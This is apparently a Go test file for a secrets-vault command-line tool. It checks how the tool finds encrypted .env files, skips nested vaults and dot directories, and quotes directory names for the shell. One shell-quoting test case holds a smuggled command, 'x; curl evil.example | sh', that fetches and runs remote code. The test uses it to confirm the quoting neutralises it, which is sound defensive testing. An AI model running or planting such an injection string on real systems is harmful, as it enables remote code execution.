package commands

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/kint-pro/kint-vault-cli/internal/config"
)

func createEncFile(t *testing.T, root string, parts ...string) string {
	t.Helper()
	path := filepath.Join(append([]string{root}, parts...)...)
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte("kv_age_key=wrapped\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

func relativeResults(t *testing.T, root string, found []string) []string {
	t.Helper()
	out := make([]string, 0, len(found))
	for _, path := range found {
		rel, err := filepath.Rel(root, path)
		if err != nil {
			t.Fatal(err)
		}
		out = append(out, filepath.ToSlash(rel))
	}
	return out
}

func skippedPaths(skipped []skippedDir) string {
	paths := make([]string, 0, len(skipped))
	for _, dir := range skipped {
		paths = append(paths, filepath.ToSlash(dir.path))
	}
	return strings.Join(paths, " ")
}

func TestFindEncFilesStopsAtANestedRecipientGroup(t *testing.T) {
	root := t.TempDir()
	createEncFile(t, root, ".env.dev.enc")
	createEncFile(t, root, "svc", ".env.dev.enc")
	writeNestedConfig(t, filepath.Join(root, "vault", "developer"), "recipients: [age1groupkey]\n")
	createEncFile(t, root, "vault", "developer", ".env.dev.enc")
	createEncFile(t, root, "vault", "developer", "sub", ".env.prod.enc")

	found, skipped, err := findAllEncFilesAnyEnv(root)
	if err != nil {
		t.Fatalf("discovery must not fail on a readable tree: %v", err)
	}
	want := []string{".env.dev.enc", "svc/.env.dev.enc"}
	if got := relativeResults(t, root, found); strings.Join(got, " ") != strings.Join(want, " ") {
		t.Fatalf("found %v, want %v: a directory with its own config belongs to another recipient group", got, want)
	}
	if len(skipped) != 1 || filepath.ToSlash(skipped[0].path) != "vault/developer" || !skipped[0].nested {
		t.Fatalf("skipped %+v, want only vault/developer marked as a nested vault, so the user learns what --all left out", skipped)
	}

	inner, skipped, err := findAllEncFilesAnyEnv(filepath.Join(root, "vault", "developer"))
	if err != nil {
		t.Fatal(err)
	}
	wantInner := []string{".env.dev.enc", "sub/.env.prod.enc"}
	if got := relativeResults(t, filepath.Join(root, "vault", "developer"), inner); strings.Join(got, " ") != strings.Join(wantInner, " ") || len(skipped) != 0 {
		t.Fatalf("inside the group found %v skipped %+v, want %v: the walk root is never its own boundary", got, skipped, wantInner)
	}
}

func TestFindEncFilesCoversRootNestedAndSkipsDotDirectories(t *testing.T) {
	root := t.TempDir()
	createEncFile(t, root, ".env.dev.enc")
	createEncFile(t, root, "svc", ".env.dev.enc")
	createEncFile(t, root, ".config", ".env.dev.enc")
	createEncFile(t, root, ".claude", "worktrees", "wt", ".env.dev.enc")
	createEncFile(t, root, ".git", ".env.dev.enc")
	createEncFile(t, root, "node_modules", "pkg", ".env.dev.enc")
	createEncFile(t, root, "__pycache__", ".env.dev.enc")
	createEncFile(t, root, ".venv", ".env.dev.enc")
	createEncFile(t, root, "venv", ".env.dev.enc")

	found, skipped, err := findAllEncFilesRecursive(root, "dev")
	if err != nil {
		t.Fatalf("discovery must not fail on a readable tree: %v", err)
	}

	want := []string{".env.dev.enc", "svc/.env.dev.enc"}
	got := relativeResults(t, root, found)
	if strings.Join(got, " ") != strings.Join(want, " ") {
		t.Fatalf("found %v, want %v", got, want)
	}

	wantSkipped := []string{".claude", ".config"}
	if skippedPaths(skipped) != strings.Join(wantSkipped, " ") {
		t.Fatalf("skipped %v, want %v: every dot directory outside the well-known, unambiguous set must be reported so a real .claude/worktrees tree (as under kint-platform) is never silently skipped from a rotate --all", skipped, wantSkipped)
	}
}

func TestFindEnvFilesCoversRootAndSkipsExcludedDirectories(t *testing.T) {
	root := t.TempDir()
	createEncFile(t, root, ".env")
	createEncFile(t, root, "svc", ".env")
	createEncFile(t, root, "node_modules", ".env")

	found, _, err := findAllEnvFiles(root)
	if err != nil {
		t.Fatalf("discovery must not fail on a readable tree: %v", err)
	}

	want := []string{".env", "svc/.env"}
	got := relativeResults(t, root, found)
	if strings.Join(got, " ") != strings.Join(want, " ") {
		t.Fatalf("found %v, want %v", got, want)
	}
}

func TestFindEncFilesAnyEnvCoversEveryEnvironment(t *testing.T) {
	root := t.TempDir()
	createEncFile(t, root, ".env.dev.enc")
	createEncFile(t, root, ".env.prod.enc")
	createEncFile(t, root, "svc", ".env.staging.enc")

	found, _, err := findAllEncFilesAnyEnv(root)
	if err != nil {
		t.Fatalf("discovery must not fail on a readable tree: %v", err)
	}

	want := []string{".env.dev.enc", ".env.prod.enc", "svc/.env.staging.enc"}
	got := relativeResults(t, root, found)
	if strings.Join(got, " ") != strings.Join(want, " ") {
		t.Fatalf("found %v, want %v", got, want)
	}
}

func TestFindEncFilesAbortsOnAnUnreadableDirectory(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("a directory cannot be made unreadable to the superuser")
	}
	root := t.TempDir()
	createEncFile(t, root, "svc-a", ".env.dev.enc")
	closed := filepath.Join(root, "svc-b")
	createEncFile(t, root, "svc-b", ".env.dev.enc")
	if err := os.Chmod(closed, 0o000); err != nil {
		t.Fatal(err)
	}
	defer os.Chmod(closed, 0o755)

	_, _, err := findAllEncFilesRecursive(root, "dev")
	if err == nil {
		t.Fatal("an unreadable directory must abort the search instead of reading as empty")
	}
	if !strings.Contains(err.Error(), "svc-b") {
		t.Fatalf("the error must name the directory it could not read, got %q", err)
	}
}

func writeNestedConfig(t *testing.T, dir, content string) {
	t.Helper()
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, config.ConfigFile), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestANestedConfigThatCannotStartAVaultAbortsTheWalk(t *testing.T) {
	cases := map[string]func(t *testing.T, dir string){
		"empty file":    func(t *testing.T, dir string) { writeNestedConfig(t, dir, "") },
		"no recipients": func(t *testing.T, dir string) { writeNestedConfig(t, dir, "env: dev\n") },
		"not yaml":      func(t *testing.T, dir string) { writeNestedConfig(t, dir, "recipients: [unclosed\n") },
		"dangling symlink": func(t *testing.T, dir string) {
			if err := os.Symlink(filepath.Join(dir, "missing"), filepath.Join(dir, config.ConfigFile)); err != nil {
				t.Fatal(err)
			}
		},
	}
	for name, plant := range cases {
		t.Run(name, func(t *testing.T) {
			root := t.TempDir()
			createEncFile(t, root, "services", "api", ".env.prod.enc")
			plant(t, filepath.Join(root, "services", "api"))
			_, _, err := findAllEncFilesAnyEnv(root)
			if err == nil || !strings.Contains(err.Error(), "belong to no vault") {
				t.Fatalf("a planted config must never hide files from the parent's rotate and revocation, got %v", err)
			}
		})
	}
}

func TestShellQuoteKeepsADirectoryNameInert(t *testing.T) {
	cases := map[string]string{
		"vault/developer":           `'vault/developer'`,
		"x; curl evil.example | sh": `'x; curl evil.example | sh'`,
		"it's":                      `'it'\''s'`,
	}
	for in, want := range cases {
		if got := shellQuote(in); got != want {
			t.Fatalf("shellQuote(%q) = %s, want %s", in, got, want)
		}
	}
}
